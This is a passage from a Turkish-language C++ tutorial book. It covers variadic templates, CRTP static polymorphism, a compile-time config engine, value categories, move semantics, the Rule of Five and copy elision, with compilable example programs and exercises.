    std::cout << "=== Variadic Templates Demo ===" << std::endl;
    
    std::cout << "\n-- Type-Safe Print --" << std::endl;
    TypeSafePrint("  Oyuncu {} seviye {} ve {} HP\n", "Berkehan", 42, 100.5);
    TypeSafePrint("  Koordinat: ({}, {}, {})\n", 10, 20.5, 30);
    
    std::cout << "\n-- Fold Expressions --" << std::endl;
    std::cout << "  Sum(1,2,3,4,5) = " << Sum(1, 2, 3, 4, 5) << std::endl;
    std::cout << "  Sum(1.1, 2.2)  = " << Sum(1.1, 2.2) << std::endl;
    std::cout << "  Min(5,2,8,1,3) = " << Min(5, 2, 8, 1, 3) << std::endl;
    
    std::cout << "\n-- PrintAll --" << std::endl;
    std::cout << "  "; PrintAll("Merhaba", 42, 3.14, 'X', true);
    
    std::cout << "\n-- sizeof... --" << std::endl;
    CountArgs(1, 2, 3);              // 3
    CountArgs("a", "b", "c", "d");   // 4
    CountArgs(42);                    // 1
    
    return 0;
}
```

---

## 20.7 — CRTP: Statik Polimorfizm (vtable Olmadan)

### 🏘️ Köylü Mantığı

Normal kalıtımda (virtual) her fonksiyon çağrısı bir tabelaya bakarak yapılır (vtable indirection). CRTP'de bu tabela yok — derleyici derleme zamanında hangi fonksiyonun çağrılacağını bilir. Yani polimorfizm var ama **maliyet yok**.

### 📌 Mini Örnek: CRTP ile Sıfır Maliyetli Polimorfizm

```cpp
// mini_crtp.cpp
// Derleme: cl /EHsc /W4 /std:c++17 /O2 mini_crtp.cpp

#include <iostream>
#include <chrono>
#include <vector>

// ═══════════════════════════════════
// Virtual (dinamik) polimorfizm
// ═══════════════════════════════════
struct IShape {
    virtual double Area() const = 0;
    virtual const char* Name() const = 0;
    virtual ~IShape() = default;
};

struct VCircle : IShape {
    double radius;
    VCircle(double r) : radius(r) {}
    double Area() const override { return 3.14159265 * radius * radius; }
    const char* Name() const override { return "Circle"; }
};

struct VSquare : IShape {
    double side;
    VSquare(double s) : side(s) {}
    double Area() const override { return side * side; }
    const char* Name() const override { return "Square"; }
};

// ═══════════════════════════════════
// CRTP (statik) polimorfizm
// ═══════════════════════════════════
template<typename Derived>
struct Shape {
    // static_cast ile derived'a eriş — virtual yok!
    double Area() const {
        return static_cast<const Derived*>(this)->AreaImpl();
    }
    const char* Name() const {
        return static_cast<const Derived*>(this)->NameImpl();
    }
    
    void Print() const {
        std::cout << "  " << Name() << ": alan = " << Area() << std::endl;
    }
};

struct Circle : Shape<Circle> {
    double radius;
    Circle(double r) : radius(r) {}
    double AreaImpl() const { return 3.14159265 * radius * radius; }
    const char* NameImpl() const { return "Circle"; }
};

struct Square : Shape<Square> {
    double side;
    Square(double s) : side(s) {}
    double AreaImpl() const { return side * side; }
    const char* NameImpl() const { return "Square"; }
};

// CRTP ile template fonksiyon — virtual olmadan polimorfik çağrı
template<typename T>
double TotalArea(const std::vector<T>& shapes) {
    double total = 0;
    for (const auto& s : shapes) total += s.Area();
    return total;
}

int main() {
    std::cout << "=== CRTP vs Virtual Demo ===" << std::endl;

    // CRTP kullanımı
    std::cout << "\n-- CRTP (statik polimorfizm) --" << std::endl;
    Circle c(5.0);
    Square s(4.0);
    c.Print();
    s.Print();
    
    std::cout << "\n-- sizeof karsilastirma --" << std::endl;
    std::cout << "  sizeof(VCircle) = " << sizeof(VCircle) 
              << " (vtable pointer dahil)" << std::endl;
    std::cout << "  sizeof(Circle)  = " << sizeof(Circle) 
              << " (vtable YOK)" << std::endl;
    
    // ── Performans karşılaştırma ──
    constexpr int N = 10'000'000;
    
    // Virtual
    {
        std::vector<VCircle> circles(N, VCircle(3.0));
        auto start = std::chrono::steady_clock::now();
        double total = 0;
        for (auto& c : circles) total += c.Area(); // vtable lookup her çağrıda
        auto us = std::chrono::duration_cast<std::chrono::microseconds>(
            std::chrono::steady_clock::now() - start).count();
        std::cout << "\n  Virtual:  " << us << " us (toplam=" << total << ")" << std::endl;
    }
    
    // CRTP
    {
        std::vector<Circle> circles(N, Circle(3.0));
        auto start = std::chrono::steady_clock::now();
        double total = TotalArea(circles); // inline edilir, vtable yok
        auto us = std::chrono::duration_cast<std::chrono::microseconds>(
            std::chrono::steady_clock::now() - start).count();
        std::cout << "  CRTP:     " << us << " us (toplam=" << total << ")" << std::endl;
    }
    
    return 0;
}
```

---

## 20.8 — 🏭 Büyük Proje: Tüm Konuları Birleştiren "Compile-Time Config Engine"

Bu proje bölümdeki **tüm konuları** tek bir uygulamada birleştirir: template, type traits, SFINAE/concepts, constexpr, variadic templates ve CRTP.

```cpp
// config_engine.cpp
// Derleme: cl /EHsc /W4 /std:c++20 config_engine.cpp
//
// Derleme zamanında çalışan bir konfigürasyon ve serialization sistemi.
// Kullanılan teknikler:
//   - Fonksiyon/sınıf template          (20.1)
//   - Type traits (özel + standart)     (20.2)
//   - SFINAE + Concepts                  (20.3, 20.4)
//   - constexpr / consteval              (20.5)
//   - Variadic templates + fold          (20.6)
//   - CRTP                               (20.7)

#include <iostream>
#include <string>
#include <cstring>
#include <array>
#include <type_traits>
#include <concepts>

// ════════════════════════════════════════════════════
// [Type Trait] Tipin serialize edilebilir olup olmadığını belirle
// ════════════════════════════════════════════════════
template<typename T>
concept BinarySerializable = std::is_trivially_copyable_v<T> && 
                              !std::is_pointer_v<T> &&
                              sizeof(T) <= 1024;

// ════════════════════════════════════════════════════
// [consteval] Derleme zamanında string hash
// ════════════════════════════════════════════════════
consteval uint32_t FieldHash(const char* name) {
    uint32_t h = 0x811c9dc5;
    while (*name) {
        h ^= static_cast<uint8_t>(*name++);
        h *= 0x01000193;
    }
    return h;
}

// ════════════════════════════════════════════════════
// [CRTP] Seri hale getirme altyapısı — türetilen sınıfa göre davranış
// ════════════════════════════════════════════════════
template<typename Derived>
struct Serializer {
    // CRTP: Derived'ın kaç alanı var?
    size_t FieldCount() const {
        return static_cast<const Derived*>(this)->FieldCountImpl();
    }
    
    // CRTP: Tüm alanları yazdır
    void DumpFields() const {
        std::cout << "  [" << static_cast<const Derived*>(this)->TypeName() 
                  << "] " << FieldCount() << " alan:" << std::endl;
        static_cast<const Derived*>(this)->DumpFieldsImpl();
    }
    
    // CRTP: Binary boyut
    constexpr size_t BinarySize() const {
        return static_cast<const Derived*>(this)->BinarySizeImpl();
    }
};

// ════════════════════════════════════════════════════
// [Variadic Template] Config alanı tanımlama
// ════════════════════════════════════════════════════
template<typename T>
struct Field {
    const char* name;
    T value;
    
    constexpr Field(const char* n, T v) : name(n), value(v) {}
};

// CTAD (Class Template Argument Deduction) guide
template<typename T>
Field(const char*, T) -> Field<T>;

// ════════════════════════════════════════════════════
// [Variadic + CRTP + constexpr] Config yapısı
// ════════════════════════════════════════════════════
template<typename... Fields>
struct Config : Serializer<Config<Fields...>> {
    std::tuple<Fields...> fields;
    
    constexpr Config(Fields... f) : fields(std::move(f)...) {}
    
    // CRTP implementasyonları
    static constexpr const char* TypeName() { return "Config"; }
    static constexpr size_t FieldCountImpl() { return sizeof...(Fields); }
    
    constexpr size_t BinarySizeImpl() const {
        return (0 + ... + sizeof(typename Fields::value)); // Fold expression
    }
    
    void DumpFieldsImpl() const {
        DumpHelper(std::index_sequence_for<Fields...>{});
    }
    
    // İsme göre değer bul (consteval hash ile)
    template<size_t I = 0>
    auto GetByHash(uint32_t hash) const {
        if constexpr (I < sizeof...(Fields)) {
            auto& field = std::get<I>(fields);
            if (FieldHash(field.name) == hash) {
                return field.value;
            }
            if constexpr (I + 1 < sizeof...(Fields)) {
                return GetByHash<I + 1>(hash);
            }
        }
        return decltype(std::get<0>(fields).value){}; // default
    }
    
private:
    template<size_t... I>
    void DumpHelper(std::index_sequence<I...>) const {
        ((PrintField(std::get<I>(fields))), ...); // Fold ile tüm alanları yazdır
    }
    
    // [Concepts] Tipin özelliğine göre farklı yazdırma
    template<typename F>
    void PrintField(const F& f) const {
        std::cout << "    " << f.name << " = ";
        
        if constexpr (std::integral<decltype(f.value)>) {
            std::cout << f.value << " [int, " << sizeof(f.value) << "B]";
        }
        else if constexpr (std::floating_point<decltype(f.value)>) {
            std::cout << f.value << " [float, " << sizeof(f.value) << "B]";
        }
        else if constexpr (std::is_same_v<decltype(f.value), bool>) {
            std::cout << (f.value ? "true" : "false") << " [bool]";
        }
        else {
            std::cout << f.value << " [other]";
        }
        
        // Compile-time hash göster
        std::cout << " (hash=0x" << std::hex << FieldHash(f.name) << std::dec << ")";
        std::cout << std::endl;
    }
};

// ════════════════════════════════════════════════════
// main: Her şeyi bir araya getir
// ════════════════════════════════════════════════════

int main() {
    std::cout << "=== Compile-Time Config Engine ===" << std::endl;
    std::cout << "(Template + Traits + Concepts + constexpr + Variadic + CRTP)\n" 
              << std::endl;
    
    // Derleme zamanında config oluştur — tüm hash'ler ve boyutlar compile-time
    auto gameConfig = Config(
        Field("max_players", 64),
        Field("tick_rate", 128),
        Field("gravity", 9.81),
        Field("friendly_fire", true),
        Field("map_size", 4096)
    );
    
    // CRTP üzerinden dump
    gameConfig.DumpFields();
    
    std::cout << "\n  Alan sayisi (compile-time) : " << gameConfig.FieldCount() << std::endl;
    std::cout << "  Binary boyut (compile-time): " << gameConfig.BinarySize() 
              << " byte" << std::endl;
    
    // consteval hash ile alan erişimi
    constexpr auto tickHash = FieldHash("tick_rate");
    std::cout << "\n  tick_rate (hash=0x" << std::hex << tickHash << std::dec 
              << "): " << gameConfig.GetByHash(tickHash) << std::endl;
    
    // Farklı config türü — aynı sistem
    std::cout << "\n--- Network Config ---" << std::endl;
    auto netConfig = Config(
        Field("port", 27015),
        Field("max_ping", 150),
        Field("bandwidth_mbps", 100.0),
        Field("compression", true)
    );
    netConfig.DumpFields();
    
    std::cout << "\n  sizeof(gameConfig) = " << sizeof(gameConfig) << std::endl;
    std::cout << "  sizeof(netConfig)  = " << sizeof(netConfig) << std::endl;
    
    std::cout << "\n[OK] Tum islemler derleme zamaninda cozumlendi, "
              << "calisma zamaninda sifir overhead." << std::endl;
    
    return 0;
}
```

---

## 20.9 — Bölüm Özeti

| Konu | Teknik | Mini Örnek | Seviye |
|------|--------|-----------|--------|
| Template basics | İnstantiation, specialization, iki fazlı derleme | `mini_template_basics.cpp` | 🟢 |
| Type Traits | `is_integral`, `is_pointer`, kendi trait'ini yaz | `mini_type_traits.cpp` | 🟡 |
| SFINAE | `enable_if`, `void_t`, metod tespiti | `mini_sfinae.cpp` | 🟠 |
| Concepts (C++20) | `concept`, `requires`, temiz kısıtlama | `mini_concepts.cpp` | 🟠 |
| constexpr/consteval | Derleme zamanı hesaplama, lookup table, string hash | `mini_constexpr.cpp` | 🟡 |
| Variadic Templates | Parameter pack, fold expression, type-safe printf | `mini_variadic.cpp` | 🟠 |
| CRTP | Statik polimorfizm, vtable eleme, benchmark | `mini_crtp.cpp` | 🔴 |
| **Config Engine** | **TÜM konuları birleştiren büyük proje** | `config_engine.cpp` | 🔴🔴 |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "Compile-Time Unit System" (Orta)

Template metaprogramming ile birim sistemi yaz:
- `Meter`, `Second`, `Kilogram` tipleri
- `auto speed = Distance(100.0) / Time(9.58)` → tip: `Meter_Per_Second`
- Yanlış birim bölümesi derleme hatası versin (`Meter / Kilogram` → hata)
- constexpr ile derleme zamanında hesaplama

### Ödev 2: "Static Reflection" (İleri)

Basit bir compile-time reflection sistemi:
- `REFLECTABLE` makrosu ile struct alanlarını kaydet
- `ForEachField(obj, visitor)` ile tüm alanları dolaş
- JSON serializasyon: herhangi bir reflectable struct'ı otomatik JSON'a çevir
- Variadic templates + CRTP + constexpr kullan

### Ödev 3: "Expression Template Matrix" (İleri — Kısım III Projesi)

Expression template ile lazy-evaluated matris kütüphanesi:
- `Matrix A, B, C; auto D = A + B * C;` — ara geçici nesne OLUŞMASIN
- CRTP ile expression tree derleme zamanında oluşturulsun
- Concepts ile sadece uyumlu boyutlarda çarpma izin versin
- SIMD intrinsic entegrasyonu için hazırlık

---

*Sonraki Bölüm: **Bölüm 21 — Move Semantics, Perfect Forwarding ve Value Categories: lvalue/rvalue/xvalue, RVO, Copy Elision***


# BÖLÜM 21: Move Semantics, Perfect Forwarding ve Value Categories

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"C++11 öncesi her nesneyi kopyalamak zorundaydık. Move semantics, kopyalamak yerine kaynakları çalmayı — yani taşımayı mümkün kıldı. Bu tek özellik, C++'ın performans tavanını bir üst seviyeye çıkardı."*

---

## 21.0 — Bu Bölümde Ne Öğreneceksin?

- **Value categories**: lvalue, rvalue, xvalue, prvalue, glvalue nedir ve neden önemlidir
- **Move semantics**: kopyalamak yerine kaynakları transfer etme mekanizması
- **Rvalue reference** (`T&&`), `std::move`, `std::forward` iç yapıları
- **Rule of Five** (ve Rule of Zero) ile doğru kaynak yönetimi
- **Copy elision** ve **RVO/NRVO**: derleyicinin kopyayı tamamen silmesi
- **Perfect forwarding**: argümanın tipini ve value category'sini kaybetmeden iletme
- **Universal references** (`T&&` template bağlamında) ve reference collapsing kuralları
- Her kavramdan sonra çalışan mini örnek + bölüm sonunda birleştirici proje

---

## 21.1 — Value Categories: Her İfadenin Bir Kimliği Var

### 🏘️ Köylü Mantığı

Her nesnenin iki özelliği var:
- **Kimliği var mı?** (Adresini alabilir misin? `&x` yazabilir misin?)
- **Taşınabilir mi?** (Kaynakları çalınabilir mi? Ömrü bitmek üzere mi?)

| Kategori | Kimlik | Taşınabilir | Örnek |
|----------|--------|-------------|-------|
| **lvalue** | ✅ Var | ❌ Hayır | `int x = 5;` → `x` bir lvalue |
| **prvalue** | ❌ Yok | ✅ Evet | `42`, `x + y`, `std::string("hi")` |
| **xvalue** | ✅ Var | ✅ Evet | `std::move(x)`, `static_cast<T&&>(x)` |

```
         expression
        /          \
     glvalue      rvalue
    /       \    /      \
 lvalue   xvalue    prvalue

glvalue = "generalized lvalue" (kimliği var)
rvalue  = "right value" (taşınabilir)
xvalue  = "eXpiring value" (kimliği var AMA taşınabilir — ömrü bitmek üzere)
```

### 📌 Mini Örnek: Value Category'leri Görselleştir

```cpp
// mini_value_categories.cpp
// Derleme: cl /EHsc /W4 /std:c++17 mini_value_categories.cpp

#include <iostream>
#include <string>
#include <type_traits>

// Overload set: verilen ifadenin value category'sini yazdırır
void Identify(int& x)       { std::cout << "  lvalue  (int&)" << std::endl; }
void Identify(int&& x)      { std::cout << "  rvalue  (int&&)" << std::endl; }
void Identify(const int& x) { std::cout << "  const lvalue (const int&)" << std::endl; }

// Template versiyonu: tip çıkarımını gösterir
template<typename T>
void ShowType(T&& arg) {
    // T&& universal reference olduğunda:
    // lvalue geçilirse → T = int&,  T&& = int& && = int&
    // rvalue geçilirse → T = int,   T&& = int&&
    
    if constexpr (std::is_lvalue_reference_v<T>) {
        std::cout << "  T = " << typeid(T).name() << "& → LVALUE algilandi" << std::endl;
    } else {
        std::cout << "  T = " << typeid(T).name() << "  → RVALUE algilandi" << std::endl;
    }
}

int main() {
    std::cout << "=== Value Categories ===" << std::endl;
    
    int x = 42;
    const int cx = 100;
    
    std::cout << "\n-- Identify overloads --" << std::endl;
    std::cout << "x:             "; Identify(x);           // lvalue
    std::cout << "42:            "; Identify(42);           // rvalue
    std::cout << "x + 1:         "; Identify(x + 1);       // rvalue (prvalue)
    std::cout << "std::move(x):  "; Identify(std::move(x));// rvalue (xvalue)
    std::cout << "cx:            "; Identify(cx);           // const lvalue
    
    std::cout << "\n-- Universal reference T&& --" << std::endl;
    std::cout << "x:             "; ShowType(x);            // T = int&
    std::cout << "42:            "; ShowType(42);           // T = int
    std::cout << "std::move(x):  "; ShowType(std::move(x));// T = int
    
    // Adres alma testi
    std::cout << "\n-- Adres testi --" << std::endl;
    std::cout << "  &x    = " << &x << " (lvalue → adres alinabilir)" << std::endl;
    // &42;     // DERLEME HATASI: rvalue'nun adresi alinamaz!
    // &(x+1);  // DERLEME HATASI: prvalue'nun adresi alinamaz!
    
    return 0;
}
```

---

## 21.2 — Move Semantics: Kopyalamak Yerine Çalmak

### 🏘️ Köylü Mantığı

Taşınma günü. İki seçenek:
1. **Kopyalama**: Her eşyanın birebir kopyasını yaptır, eski evde de aynıları kalsın. (Pahalı!)
2. **Taşıma (move)**: Eşyaları olduğu gibi yeni eve taşı, eski ev boş kalsın. (Ucuz!)

Move semantics, ikinci seçenektir. Nesnenin iç kaynaklarını (heap bellek, dosya handle'ları, soketler) **çalar** ve orijinali boş/geçersiz bırakır.

### 📌 Mini Örnek: Kopyalama vs Taşıma Performansı

```cpp
// mini_move_basics.cpp
// Derleme: cl /EHsc /W4 /std:c++17 mini_move_basics.cpp

#include <iostream>
#include <cstring>
#include <utility>
#include <chrono>
#include <vector>

// Büyük veri taşıyan sınıf — move'un etkisini görmek için
class HeavyBuffer {
    char* data_;
    size_t size_;
    static int copyCount_;
    static int moveCount_;

public:
    // Constructor
    explicit HeavyBuffer(size_t size) : data_(new char[size]), size_(size) {
        memset(data_, 'X', size);
    }
    
    // Destructor
    ~HeavyBuffer() { delete[] data_; }
    
    // ── Copy Constructor: DERİN KOPYA (pahalı!) ──
    HeavyBuffer(const HeavyBuffer& other) : data_(new char[other.size_]), size_(other.size_) {
        memcpy(data_, other.data_, size_); // N byte kopyala
        copyCount_++;
    }
    
    // ── Move Constructor: POINTER ÇALMA (bedava!) ──
    HeavyBuffer(HeavyBuffer&& other) noexcept : data_(other.data_), size_(other.size_) {
        other.data_ = nullptr;  // Orijinali "boşalt" — artık geçersiz
        other.size_ = 0;
        moveCount_++;
    }
    
    // ── Copy Assignment ──
    HeavyBuffer& operator=(const HeavyBuffer& other) {
        if (this != &other) {
            delete[] data_;
            data_ = new char[other.size_];
            size_ = other.size_;
            memcpy(data_, other.data_, size_);
            copyCount_++;
        }
        return *this;
    }
    
    // ── Move Assignment ──
    HeavyBuffer& operator=(HeavyBuffer&& other) noexcept {
        if (this != &other) {
            delete[] data_;
            data_ = other.data_;    // Pointer'ı çal
            size_ = other.size_;
            other.data_ = nullptr;  // Orijinali boşalt
            other.size_ = 0;
            moveCount_++;
        }
        return *this;
    }
    
    size_t Size() const { return size_; }
    bool IsValid() const { return data_ != nullptr; }
    
    static void PrintStats() {
        std::cout << "    Kopya: " << copyCount_ << ", Tasima: " << moveCount_ << std::endl;
    }
    static void ResetStats() { copyCount_ = 0; moveCount_ = 0; }
};

int HeavyBuffer::copyCount_ = 0;
int HeavyBuffer::moveCount_ = 0;

int main() {
    std::cout << "=== Move Semantics Demo ===" << std::endl;
    constexpr size_t BUFFER_SIZE = 10 * 1024 * 1024; // 10 MB
    
    // ── 1. Kopyalama vs taşıma ──
    std::cout << "\n-- Tek nesne: kopya vs move --" << std::endl;
    
    HeavyBuffer original(BUFFER_SIZE);
    std::cout << "  original: " << original.Size() << " byte, valid=" 
              << original.IsValid() << std::endl;
    
    // Kopyalama — 10 MB memcpy
    HeavyBuffer::ResetStats();
    auto start = std::chrono::steady_clock::now();
    HeavyBuffer copied = original; // Copy constructor
    auto copyTime = std::chrono::duration_cast<std::chrono::microseconds>(
        std::chrono::steady_clock::now() - start).count();
    
    std::cout << "  Kopyalama: " << copyTime << " us";
    HeavyBuffer::PrintStats();
    
    // Taşıma — sadece pointer kopyala
    HeavyBuffer::ResetStats();
    start = std::chrono::steady_clock::now();
    HeavyBuffer moved = std::move(original); // Move constructor
    auto moveTime = std::chrono::duration_cast<std::chrono::microseconds>(
        std::chrono::steady_clock::now() - start).count();
    
    std::cout << "  Tasima:    " << moveTime << " us";
    HeavyBuffer::PrintStats();
    
    std::cout << "  Hizlanma:  " << (copyTime / std::max(1LL, moveTime)) << "x" << std::endl;
    std::cout << "  original (move sonrasi): valid=" << original.IsValid() << std::endl;
    
    // ── 2. vector push_back: kopya vs move ──
    std::cout << "\n-- vector push_back (1000 x 1MB) --" << std::endl;
    constexpr int COUNT = 1000;
    constexpr size_t SMALL = 1024 * 1024; // 1 MB
    
    // Kopyalama ile
    HeavyBuffer::ResetStats();
    {
        std::vector<HeavyBuffer> vec;
        vec.reserve(COUNT);
        start = std::chrono::steady_clock::now();
        for (int i = 0; i < COUNT; i++) {
            HeavyBuffer tmp(SMALL);
            vec.push_back(tmp); // KOPYA — her seferinde 1 MB kopyalanır
        }
        copyTime = std::chrono::duration_cast<std::chrono::milliseconds>(
            std::chrono::steady_clock::now() - start).count();
    }
    std::cout << "  push_back (kopya): " << copyTime << " ms";
    HeavyBuffer::PrintStats();
    
    // Taşıma ile
    HeavyBuffer::ResetStats();
    {
        std::vector<HeavyBuffer> vec;
        vec.reserve(COUNT);
        start = std::chrono::steady_clock::now();
        for (int i = 0; i < COUNT; i++) {
            vec.push_back(HeavyBuffer(SMALL)); // MOVE — geçici rvalue otomatik taşınır
        }
        moveTime = std::chrono::duration_cast<std::chrono::milliseconds>(
            std::chrono::steady_clock::now() - start).count();
    }
    std::cout << "  push_back (move):  " << moveTime << " ms";
    HeavyBuffer::PrintStats();
    
    // emplace_back ile (in-place construction — move bile yok!)
    HeavyBuffer::ResetStats();
    {
        std::vector<HeavyBuffer> vec;
        vec.reserve(COUNT);
        start = std::chrono::steady_clock::now();
        for (int i = 0; i < COUNT; i++) {
            vec.emplace_back(SMALL); // Dogrudan vector icinde construct et
        }
        auto emplaceTime = std::chrono::duration_cast<std::chrono::milliseconds>(
            std::chrono::steady_clock::now() - start).count();
        std::cout << "  emplace_back:      " << emplaceTime << " ms";
        HeavyBuffer::PrintStats();
    }
    
    return 0;
}
```

---

## 21.3 — Rule of Five (ve Rule of Zero)

### 🔬 Kural

Eğer aşağıdakilerden **birini** yazıyorsan, **hepsini** yazmalısın:

| # | Fonksiyon | İmza |
|---|-----------|------|
| 1 | Destructor | `~T()` |
| 2 | Copy constructor | `T(const T&)` |
| 3 | Copy assignment | `T& operator=(const T&)` |
| 4 | Move constructor | `T(T&&) noexcept` |
| 5 | Move assignment | `T& operator=(T&&) noexcept` |

**Rule of Zero**: Eğer sınıfın sadece `unique_ptr`, `shared_ptr`, `string`, `vector` gibi RAII nesneleri içeriyorsa → **hiçbirini yazma**. Derleyicinin ürettiği default versiyonlar doğru çalışır.

### 📌 Mini Örnek: Rule of Five vs Rule of Zero

```cpp
// mini_rule_of_five.cpp
// Derleme: cl /EHsc /W4 /std:c++17 mini_rule_of_five.cpp

#include <iostream>
#include <memory>
#include <string>
#include <vector>
#include <cstring>

// ══════════════════════════════════════
// 1. Rule of Five: Ham kaynak yönetimi
// ══════════════════════════════════════
class RawSocket {
    int fd_;          // Soket dosya tanıtıcısı (simüle)
    char* buffer_;    // Okuma buffer'ı
    size_t bufSize_;

public:
    explicit RawSocket(int fd, size_t bufSize = 4096) 
        : fd_(fd), buffer_(new char[bufSize]), bufSize_(bufSize) {
        std::cout << "    [RawSocket] Constructor (fd=" << fd_ << ")" << std::endl;
    }
    
    // 1. Destructor
    ~RawSocket() {
        delete[] buffer_;
        if (fd_ >= 0) {
            std::cout << "    [RawSocket] Close (fd=" << fd_ << ")" << std::endl;
            fd_ = -1; // closesocket(fd_) simülasyonu
        }
    }
    
    // 2. Copy constructor — derin kopya
    RawSocket(const RawSocket& other) 
        : fd_(other.fd_ + 100), // Yeni soket aç (simüle: farklı fd)
          buffer_(new char[other.bufSize_]), bufSize_(other.bufSize_) {
        memcpy(buffer_, other.buffer_, bufSize_);
        std::cout << "    [RawSocket] Copy (fd=" << fd_ << ")" << std::endl;
    }
    
    // 3. Copy assignment
    RawSocket& operator=(const RawSocket& other) {
        if (this != &other) {
            delete[] buffer_;
            fd_ = other.fd_ + 100;
            bufSize_ = other.bufSize_;
            buffer_ = new char[bufSize_];
            memcpy(buffer_, other.buffer_, bufSize_);
            std::cout << "    [RawSocket] Copy= (fd=" << fd_ << ")" << std::endl;
        }
        return *this;
    }
    
    // 4. Move constructor — kaynakları çal
    RawSocket(RawSocket&& other) noexcept
        : fd_(other.fd_), buffer_(other.buffer_), bufSize_(other.bufSize_) {
        other.fd_ = -1;
        other.buffer_ = nullptr;
        other.bufSize_ = 0;
        std::cout << "    [RawSocket] Move (fd=" << fd_ << ")" << std::endl;
    }
    
    // 5. Move assignment
    RawSocket& operator=(RawSocket&& other) noexcept {
        if (this != &other) {
            delete[] buffer_;
            fd_ = other.fd_;
            buffer_ = other.buffer_;
            bufSize_ = other.bufSize_;
            other.fd_ = -1;
            other.buffer_ = nullptr;
            other.bufSize_ = 0;
            std::cout << "    [RawSocket] Move= (fd=" << fd_ << ")" << std::endl;
        }
        return *this;
    }
    
    int Fd() const { return fd_; }
};

// ══════════════════════════════════════
// 2. Rule of Zero: RAII nesneleriyle otomatik yönetim
// ══════════════════════════════════════
class SmartSocket {
    // unique_ptr + custom deleter → otomatik temizlik
    // string, vector → otomatik kopyalama/taşıma
    // HIÇ BİR special member fonksiyon yazmıyoruz!
    
    struct SocketDeleter {
        void operator()(int* fd) {
            if (fd && *fd >= 0) {
                std::cout << "    [SmartSocket] Auto-close (fd=" << *fd << ")" << std::endl;
            }
            delete fd;
        }
    };
    
    std::unique_ptr<int, SocketDeleter> fd_;
    std::vector<char> buffer_;
    std::string label_;

public:
    SmartSocket(int fd, size_t bufSize, std::string label)
        : fd_(new int(fd)), buffer_(bufSize, '\0'), label_(std::move(label)) {
        std::cout << "    [SmartSocket] Constructor (" << label_ << ")" << std::endl;
    }
    
    // MOVE otomatik çalışır (unique_ptr move-only, vector/string movable)
    // COPY yasak (unique_ptr kopyalanamaz → sınıf da kopyalanamaz)
    // Destructor otomatik (unique_ptr kendi temizler)
    // = RULE OF ZERO — hiçbir şey yazmadık!
    
    const std::string& Label() const { return label_; }
};

int main() {
    std::cout << "=== Rule of Five vs Zero ===" << std::endl;
    
    std::cout << "\n-- Rule of Five --" << std::endl;
    {
        RawSocket s1(10);
        RawSocket s2 = std::move(s1);     // Move constructor
        RawSocket s3(20);
        s3 = std::move(s2);               // Move assignment
        std::cout << "  s1.fd = " << s1.Fd() << " (moved-from)" << std::endl;
    } // Destructor'lar çağrılır
    
    std::cout << "\n-- Rule of Zero --" << std::endl;
    {
        SmartSocket s1(42, 1024, "Primary");
        SmartSocket s2 = std::move(s1);   // Otomatik move!
        std::cout << "  s2.label = " << s2.Label() << std::endl;
    } // Otomatik temizlik!
    
    std::cout << "\n[OK] Rule of Zero: daha az kod, daha az hata." << std::endl;
    
    return 0;
}
```

---

## 21.4 — std::move: Aslında Hiçbir Şey Taşımaz

### 🔬 Kritik Gerçek

`std::move`, hiçbir şeyi taşımaz! Sadece bir **cast** yapar: lvalue'yu rvalue reference'a dönüştürür. Gerçek taşıma, move constructor veya move assignment operatörü tarafından yapılır.

```cpp
// std::move'un gerçek implementasyonu:
template<typename T>
constexpr std::remove_reference_t<T>&& move(T&& t) noexcept {
    return static_cast<std::remove_reference_t<T>&&>(t);
}
// Sadece static_cast! Çalışma zamanında HİÇBİR ŞEY yapmaz.
// Derleyiciye "bu nesneyi rvalue olarak ele al" demenin yolu.
```

### 📌 Mini Örnek: std::move'un Gerçekte Ne Yaptığı

```cpp
// mini_move_truth.cpp
// Derleme: cl /EHsc /W4 /std:c++17 mini_move_truth.cpp

#include <iostream>
#include <string>
#include <vector>

int main() {
    std::cout << "=== std::move Gercegi ===" << std::endl;
    
    std::string name = "Berkehan";
    std::cout << "  move ONCESI: name = '" << name << "'" << std::endl;
    
    // std::move sadece cast yapar — henüz taşıma YOK!
    std::string&& ref = std::move(name);
    std::cout << "  move CAST sonrasi: name = '" << name << "' (hala dolu!)" << std::endl;
    std::cout << "  ref, name'in rvalue ref'i: '" << ref << "'" << std::endl;
    
    // Gerçek taşıma: move constructor çağrıldığında olur
    std::string stolen = std::move(name); // BURADA taşıma gerçekleşir
    std::cout << "  TASIMA sonrasi: name = '" << name << "' (bos!)" << std::endl;
    std::cout << "  stolen = '" << stolen << "'" << std::endl;
    
    // ── const nesneye move yapılamaz! ──
    std::cout << "\n-- const + move --" << std::endl;
    const std::string cname = "Sabit";
    std::string attempt = std::move(cname); // Move ÇALIŞMAZ → kopya yapılır!
    std::cout << "  cname (const): '" << cname << "' (hala dolu — move basarisiz)" 
              << std::endl;
    std::cout << "  attempt: '" << attempt << "' (kopya alindi)" << std::endl;
    
    // ── Moved-from nesneler: geçerli ama belirsiz durum ──
    std::cout << "\n-- Moved-from durum --" << std::endl;
    std::vector<int> v1 = {1, 2, 3, 4, 5};
    std::vector<int> v2 = std::move(v1);
    
    std::cout << "  v1.size() = " << v1.size() << " (genellikle 0, ama garanti yok)" 
              << std::endl;
    std::cout << "  v2.size() = " << v2.size() << std::endl;
    
    // Moved-from nesneye yapilabilecekler: assign veya destroy. O kadar.
    v1 = {10, 20}; // Yeniden atama — güvenli
    std::cout << "  v1 yeniden atandi: size=" << v1.size() << std::endl;
    
    return 0;
}
```

---

## 21.5 — Copy Elision ve RVO/NRVO

### 🏘️ Köylü Mantığı

Bir fabrikada ürünü üretip depoya koyuyorsun (fonksiyon içinde nesne oluştur). Sonra depodan alıp kamyona yüklüyorsun (return). Sonra kamyondan indirip mağazaya koyuyorsun (çağıran taraf). RVO diyor ki: "Neden üçüncü adım? Ürünü doğrudan mağazaya üret." Kopyalama yok, taşıma yok — doğrudan hedefte inşa et.

### 📌 Mini Örnek: Derleyicinin Kopyayı Silmesi

```cpp
// mini_copy_elision.cpp
// Derleme: cl /EHsc /W4 /std:c++17 mini_copy_elision.cpp

#include <iostream>

class Widget {
    int id_;
public:
    Widget(int id) : id_(id) {
        std::cout << "    Constructor (" << id_ << ")" << std::endl;
    }
    Widget(const Widget& w) : id_(w.id_) {
        std::cout << "    Copy Constructor (" << id_ << ")" << std::endl;
    }
    Widget(Widget&& w) noexcept : id_(w.id_) {
        std::cout << "    Move Constructor (" << id_ << ")" << std::endl;
        w.id_ = -1;
    }
    ~Widget() {
